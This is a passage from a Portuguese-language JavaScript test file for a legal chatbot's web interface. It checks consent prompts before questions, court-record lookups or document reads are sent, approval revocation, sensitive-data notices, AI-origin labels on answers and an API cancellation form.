    const b = await esperar(() => balao(document));
    b.querySelector('.recusar').click();
    await esperar(() => bolha(document)?.querySelector('.caixa.erro'));
    expect(bolha(document).querySelector('.caixa.erro').textContent).toMatch(/Sem a sua aprovação/);
    expect(pedidos).toEqual([]);
  });

  it('com a aprovação guardada, não mostra o balão de entrada', async () => {
    const { window, document, pedidos } = abrirComAprovacao({ guardada: { id: 'ap_9', versao: VERSAO, finalidades: ENTRADA } });
    enviar(window, PERGUNTA);
    await esperar(() => pedidos.length === 1);
    expect(pedidos[0]['X-Aprovacao']).toBe('ap_9');
    expect(balao(document)).toBeNull();
  });

  it('a consulta processual pede a autorização própria antes de enviar o número', async () => {
    const { window, document, usos, consultas } = abrirComAprovacao();
    await esperar(() => balao(document));
    autorizar(document);
    await esperar(() => !balao(document));
    enviar(window, CNJ);
    const b = await esperar(() => balao(document)?.dataset.tipo === 'consulta_processual' && balao(document));
    expect(b.textContent).toMatch(/DataJud/);
    expect(consultas).toEqual([]);
    autorizar(document);
    await esperar(() => consultas.length === 1);
    expect(usos).toEqual(['consulta_processual']);
    expect(consultas[0]['X-Aprovacao']).toBe('ap_1');
  });

  it('abrir o card da consulta processual já mostra o balão dela', async () => {
    const { document } = abrirComAprovacao({ guardada: { id: 'ap_1', versao: VERSAO, finalidades: ENTRADA } });
    await new Promise(ok => setTimeout(ok, 20));
    document.querySelector('.help-card[data-processo]').click();
    const b = await esperar(() => balao(document));
    expect(b.dataset.tipo).toBe('consulta_processual');
  });

  it('escolher um arquivo mostra o balão da leitura; sem autorizar, o documento não é enviado', async () => {
    const { window, document, documentos } = abrirComAprovacao({ guardada: { id: 'ap_1', versao: VERSAO, finalidades: ENTRADA } });
    await new Promise(ok => setTimeout(ok, 20));
    enviarArquivo(window, 'atestado.pdf', 'application/pdf');
    const b = await esperar(() => balao(document));
    expect(b.dataset.tipo).toBe('ler_documentos');
    expect(b.textContent).toMatch(/dados de saúde/);
    b.querySelector('.recusar').click();
    await esperar(() => bolha(document)?.querySelector('.caixa.erro'));
    expect(bolha(document).querySelector('.caixa.erro').textContent).toMatch(/não leio o documento/);
    expect(documentos).toEqual([]);
  });

  it('autorizada a leitura, o documento sai com o código', async () => {
    const { window, document, documentos, usos } = abrirComAprovacao({ guardada: { id: 'ap_1', versao: VERSAO, finalidades: ENTRADA } });
    await new Promise(ok => setTimeout(ok, 20));
    enviarArquivo(window, 'atestado.pdf', 'application/pdf');
    await esperar(() => balao(document));
    autorizar(document);
    await esperar(() => documentos.length === 1);
    expect(usos).toEqual(['ler_documentos']);
    expect(documentos[0]['X-Aprovacao']).toBe('ap_1');
  });

  it('428 do servidor (aprovação revogada) mostra o balão de novo e reenvia', async () => {
    const recusa = () => ({ ok: false, status: 428, json: async () => ({ detail: 'x' }),
                            headers: { get: n => ({ 'X-Aprovacao-Versao': VERSAO, 'X-Aprovacao-Finalidade': 'entrada' })[n] } });
    const ok = () => ({ ok: true, status: 200, body: corpoEmPedacos([sse(FINAL)]) });
    const { window, document, pedidos } = abrirComAprovacao({ guardada: { id: 'ap_revogada', versao: VERSAO, finalidades: ENTRADA },
                                                              respostas: [recusa, ok] });
    enviar(window, PERGUNTA);
    await esperar(() => balao(document));
    expect(window.localStorage.getItem('lexo_aprovacao')).toBeNull();
    autorizar(document);
    await esperar(() => pedidos.length === 2);
    expect(pedidos.map(h => h['X-Aprovacao'])).toEqual(['ap_revogada', 'ap_1']);
  });

  it('avisa quais categorias de dado sensível saíram da pergunta', async () => {
    const aviso = { tipo: 'dados_sensiveis', categorias: ['saude'],
                    mensagem: 'Para proteger você, retiramos da pergunta o que identificava dado de saúde.' };
    const { document } = perguntarCom([sse(aviso), sse(FINAL)]);
    const caixa = await esperar(() => bolha(document)?.querySelector('.caixa.aviso'));
    expect(caixa.textContent).toBe(aviso.mensagem);
  });

  it('cada resposta diz que foi escrita por IA e com qual modelo', async () => {
    const { document } = perguntarCom([sse({ ...FINAL, modelo: 'qwen/qwen3.8-27b' })]);
    const rotulo = await esperar(() => bolha(document)?.querySelector('.origem-ia'));
    expect(rotulo.textContent).toBe('Resposta gerada por inteligência artificial (modelo qwen/qwen3.8-27b). Confira as fontes.');
  });

  it('resposta fixa mostra só "Resposta automática da Lexo.AI", sem falar em IA', async () => {
    const { document } = perguntarCom([sse({ ...FINAL, status: 'fixa', modelo: null })]);
    const rotulo = await esperar(() => bolha(document)?.querySelector('.origem-ia'));
    expect(rotulo.textContent).toBe('Resposta automática da Lexo.AI');
    expect(rotulo.textContent).not.toMatch(/inteligência artificial/);
  });

  it('a página avisa que a conversa é com uma inteligência artificial', () => {
    const { document } = abrirPagina('index.html');
    expect(document.querySelector('.privacy').textContent).toMatch(/inteligência artificial, não com uma pessoa/);
  });

  it('o rodapé liga os Termos de Uso e a Privacidade', () => {
    const { document } = abrirPagina('index.html');
    expect(document.querySelector('.footer a[href="/termos"]')).not.toBeNull();
    expect(document.querySelector('.footer a[href="/privacidade"]')).not.toBeNull();
  });
});

describe('Política de Privacidade: revogar a aprovação', () => {
  it('revoga no servidor e apaga o código do navegador', async () => {
    const apagados = [];
    const p = abrirPagina('privacidade.html', {
      '/api/aprovacao/ap_7': opcoes => { apagados.push(opcoes.method); return respostaJson({ revogada: true }); },
    }, { localStorage: { lexo_aprovacao: JSON.stringify({ id: 'ap_7', versao: 'v' }) } });
    p.document.getElementById('revogar').click();
    await esperar(() => p.document.getElementById('estadoAprovacao').textContent.startsWith('Aprovação revogada'));
    expect(apagados).toEqual(['DELETE']);
    expect(p.window.localStorage.getItem('lexo_aprovacao')).toBeNull();
  });
});

describe('cancelamento da API', () => {
  it('só libera com a chave e a confirmação, e mostra o protocolo', async () => {
    const pedidos = [];
    const p = abrirPagina('cancelar.html', {
      '/v1/cancelar': opcoes => { pedidos.push(opcoes.headers.Authorization);
                                  return respostaJson({ cancelado: true, protocolo: 'cn_1', data: '2026-12-12', id_chave: 'ab12' }); },
    });
    const doc = p.document, ev = nome => new p.window.Event(nome, { bubbles: true });
    const botao = doc.getElementById('botao');
    doc.getElementById('chave').value = 'lx_abc';
    doc.getElementById('chave').dispatchEvent(ev('input'));
    expect(botao.disabled).toBe(true);
    doc.getElementById('certeza').checked = true;
    doc.getElementById('certeza').dispatchEvent(ev('change'));
    expect(botao.disabled).toBe(false);
    doc.getElementById('cancelar').dispatchEvent(new p.window.Event('submit', { cancelable: true }));
    await esperar(() => doc.getElementById('resultado').textContent.includes('cn_1'));
    expect(pedidos).toEqual(['Bearer lx_abc']);
  });
});
